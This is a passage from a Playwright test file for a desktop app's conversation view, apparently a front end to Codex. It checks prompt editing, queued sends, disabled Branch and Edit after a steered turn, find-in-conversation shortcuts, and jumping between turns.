  const box = last.getByRole('group', { name: 'Edit the prompt' });
  const text = box.getByRole('textbox', { name: 'The prompt' });
  await expect(text).toBeFocused();
  await expect(text).toHaveValue('Now run them again');
  await expect(box).toContainText('Replaces this prompt and drops its answer. Only the conversation goes back: files stay as they are now.');
  await text.press('Escape');
  await expect(box).toHaveCount(0);
  await expect(last.locator('.c-user')).toHaveText('Now run them again');
  await last.locator('.c-edit-prompt').click();
  await text.fill('Run only the parser tests');
  await text.press('Shift+Enter');
  await text.pressSequentially('then the rest');
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-edit.png') });
  await text.press('Enter');
  await expect(box).toHaveCount(0);
  expect((await asked()).filter((m) => m.kind === 'edit' || m.kind === 'send' || m.kind === 'interrupt')).toEqual([
    { kind: 'edit', tab, turn: 't3', text: 'Run only the parser tests\nthen the rest' },
  ]);
});

test("an edit left open as a prompt goes: kept, Send waiting with why; once its turn isn't the last, the text in the composer", async () => {
  await open();
  await showWhole(demoEndedConversation());
  const last = page.locator('.c-turn').last();
  await last.hover();
  await last.locator('.c-edit-prompt').click();
  const box = last.getByRole('group', { name: 'Edit the prompt' });
  await box.getByRole('textbox', { name: 'The prompt' }).fill('Run only the parser tests');
  // A prompt on its way (`tessera send`): the box stays, its text kept, Send waiting.
  const queue = (sending: boolean) => page.evaluate(([t, x]) => { window.__convDemo?.show({ kind: 'queue', tab: t, queue: { rows: [], note: null, sending: x } }); }, [tab, sending] as const);
  await queue(true);
  await expect(box.getByRole('button', { name: 'Send' })).toBeDisabled();
  await expect(box).toContainText('Wait for Codex to finish the turn first.');
  await expect(box.getByRole('textbox', { name: 'The prompt' })).toHaveValue('Run only the parser tests');
  // Its turn starts: this prompt is no longer the last, and what was written goes to the composer.
  const c = demoEndedConversation();
  await showWhole({ ...c, turns: [...c.turns, { id: 't4', state: 'running', error: null, items: [{ id: 'u4', kind: 'user', text: 'From tessera send', status: 'done', cut: 0 }] }] });
  await queue(false);
  await expect(page.getByRole('group', { name: 'Edit the prompt' })).toHaveCount(0);
  await expect(page.locator('.c-composer .c-input')).toHaveValue('Run only the parser tests');
  expect((await asked()).filter((m) => m.kind === 'edit')).toEqual([]);
});

test("an edit left open untouched: why it can't go, whatever that is; it just closes once its turn isn't the last", async () => {
  await open();
  const c = demoEndedConversation();
  await showWhole(c);
  const last = page.locator('.c-turn').last();
  await last.hover();
  await last.locator('.c-edit-prompt').click();
  const box = last.getByRole('group', { name: 'Edit the prompt' });
  await expect(box.getByRole('textbox', { name: 'The prompt' })).toHaveValue('Now run them again');
  // Its turn's first items left out for the limits: not "wait for Codex".
  await showWhole({ ...c, turns: c.turns.slice(-1), dropped: 40, droppedTurn: 't2' });
  await expect(box).toContainText('The start of this turn was left out, so its prompt can’t be edited.');
  await expect(box.getByRole('button', { name: 'Send' })).toBeDisabled();
  // A turn from `tessera send`: the box goes, and the prompt already sent isn't put in the composer.
  await showWhole({ ...c, turns: [...c.turns, { id: 't4', state: 'running', error: null, items: [{ id: 'u4', kind: 'user', text: 'From tessera send', status: 'done', cut: 0 }] }] });
  await expect(page.getByRole('group', { name: 'Edit the prompt' })).toHaveCount(0);
  await expect(page.locator('.c-composer .c-input')).toHaveValue('');
});

test('past a turn with a prompt added as it ran: Branch and Edit shown, refused, saying why', async () => {
  await open();
  const c = demoEndedConversation();
  const steered = c.turns.map((t) => (t.id === 't3' ? { ...t, items: [...t.items, { id: 'u3b', kind: 'user' as const, text: 'and the slow ones', status: 'done' as const, cut: 0 }] } : t));
  await showWhole({ ...c, turns: steered });
  const why = 'Not yet past a turn with a prompt added as it ran: Codex may not go back as shown.';
  // t1 and t2 would drop t3; from t3 nothing is dropped.
  await expect(page.locator('.c-branch')).toHaveCount(3);
  for (const i of [0, 1]) {
    await expect(page.locator('.c-turn').nth(i).locator('.c-branch')).toBeDisabled();
    await expect(page.locator('.c-turn').nth(i).locator('.c-branch')).toHaveAttribute('title', why);
  }
  await expect(page.locator('.c-turn').last().locator('.c-branch')).toBeEnabled();
  await expect(page.locator('.c-edit-prompt')).toBeDisabled();
  await expect(page.locator('.c-edit-prompt')).toHaveAttribute('title', why);
});

test('agy: Copy, but neither Branch nor Edit', async () => {
  await open();
  await showWhole(demoEndedConversation(), { ...demoHead, kind: 'agy' });
  await expect(page.locator('.c-copy')).toHaveCount(2);
  await expect(page.locator('.c-branch, .c-edit-prompt')).toHaveCount(0);
});

// MARK: Find, Jump to the End, by turns

const scrolled = () => page.evaluate(() => {
  const el = document.querySelector('.c-scroll');
  if (el === null) return { top: -1, end: -1, turnAt: -1 };
  const view = el.getBoundingClientRect().top;
  // The turn whose top is at the top of the view.
  const turnAt = [...el.querySelectorAll('.c-turn')].findIndex((t) => Math.abs(t.getBoundingClientRect().top - view) < 2);
  return { top: el.scrollTop, end: el.scrollHeight - el.clientHeight, turnAt };
});
const marked = () => page.evaluate(() => [CSS.highlights.get('c-find')?.size ?? 0, CSS.highlights.get('c-find-now')?.size ?? 0]);

test("⌘F: the matches in the turns marked and counted, ⌘G and Return go through them; Esc closes the field and doesn't stop the turn", async () => {
  await open();
  await showWhole(demoLongConversation());
  await page.locator('.c-input').focus();
  await page.keyboard.press('Meta+f');
  const field = page.getByRole('textbox', { name: 'Find in the conversation' });
  await expect(field).toBeFocused();
  await field.pressSequentially('parser');
  // In each prompt and each answer, not in the field or the buttons.
  await expect(page.locator('.c-find-count')).toHaveText(/^\d+ of 24$/);
  expect(await marked()).toEqual([24, 1]);
  const at = async () => Number((await page.locator('.c-find-count').textContent())?.split(' ')[0]);
  const first = await at();
  await field.press('Enter');
  expect(await at()).toBe(first % 24 + 1);
  await field.press('Shift+Enter');
  await page.keyboard.press('Meta+g');
  await page.keyboard.press('Meta+Shift+g');
  expect(await at()).toBe(first);
  // The one shown is in view.
  const inView = await page.evaluate(() => {
    const r = [...(CSS.highlights.get('c-find-now') ?? [])][0];
    const v = document.querySelector('.c-scroll')?.getBoundingClientRect();
    if (!(r instanceof Range) || v === undefined) return false;
    const b = r.getBoundingClientRect();
    return b.top >= v.top && b.bottom <= v.bottom;
  });
  expect(inView).toBe(true);
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-find.png') });
  // Across a word in bold, as it reads; its case counts only with a capital in it.
  await field.fill('');
  await field.pressSequentially('the parser keeps');
  await expect(page.locator('.c-find-count')).toHaveText(/ of 12$/);
  await field.fill('');
  await field.pressSequentially('Parser');
  await expect(page.locator('.c-find-count')).toHaveText('No match');
  expect(await marked()).toEqual([0, 0]);
  await field.fill('');
  await field.pressSequentially('npm test');
  await expect(page.locator('.c-find-count')).toHaveText(/ of 12$/);
  await field.press('Escape');
  await expect(field).toHaveCount(0);
  expect(await marked()).toEqual([0, 0]);
  await expect(page.locator('.c-input')).toBeFocused();
  // ⌘F again: the last search, chosen to type over.
  await page.keyboard.press('Meta+f');
  await expect(field).toHaveValue('npm test');
  await expect(page.locator('.c-find-count')).toHaveText(/ of 12$/);
  await page.getByRole('button', { name: 'Done' }).click();
  // Esc in the field with a turn running doesn't stop it.
  await open();
  await page.keyboard.press('Meta+f');
  await field.pressSequentially('parse');
  await field.press('Escape');
  await expect(field).toHaveCount(0);
  expect((await asked()).filter((m) => m.kind === 'interrupt')).toEqual([]);
});

test('Jump to the End when away from it; ⌥⌘↓ and ⌥⌘↑ go by turns, and past the last to the end', async () => {
  await open();
  await showWhole(demoLongConversation());
  const jump = page.getByRole('button', { name: 'Jump to the end' });
  const atEnd = (s: { top: number; end: number }) => Math.abs(s.end - s.top) < 2;
  await expect.poll(async () => { const s = await scrolled(); return s.end > 0 && atEnd(s); }).toBe(true);
  await expect(jump).toHaveCount(0);
  await page.evaluate(() => { document.querySelector('.c-scroll')?.scrollTo({ top: 0 }); });
  await expect(jump).toBeVisible();
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-jump.png') });
  await jump.click();
  await expect.poll(async () => atEnd(await scrolled())).toBe(true);
  await expect(jump).toHaveCount(0);

  // The fourth turn at the top: down to the fifth, up to the fourth and the third.
  await page.evaluate(() => {
    const el = document.querySelector('.c-scroll');
    const t = el?.querySelectorAll('.c-turn')[3];
    if (el != null && t !== undefined) el.scrollTop += t.getBoundingClientRect().top - el.getBoundingClientRect().top;
  });
  expect((await scrolled()).turnAt).toBe(3);
  await page.locator('.c-input').focus();
  await page.keyboard.press('Alt+Meta+ArrowDown');
  expect((await scrolled()).turnAt).toBe(4);
  await page.keyboard.press('Alt+Meta+ArrowUp');
  await page.keyboard.press('Alt+Meta+ArrowUp');
  expect((await scrolled()).turnAt).toBe(2);
  for (let i = 0; i < 12; i++) await page.keyboard.press('Alt+Meta+ArrowDown');
  expect(atEnd(await scrolled())).toBe(true);
  await expect(jump).toHaveCount(0);
  // Nothing typed into the composer by them.
  await expect(page.locator('.c-input')).toHaveValue('');
});
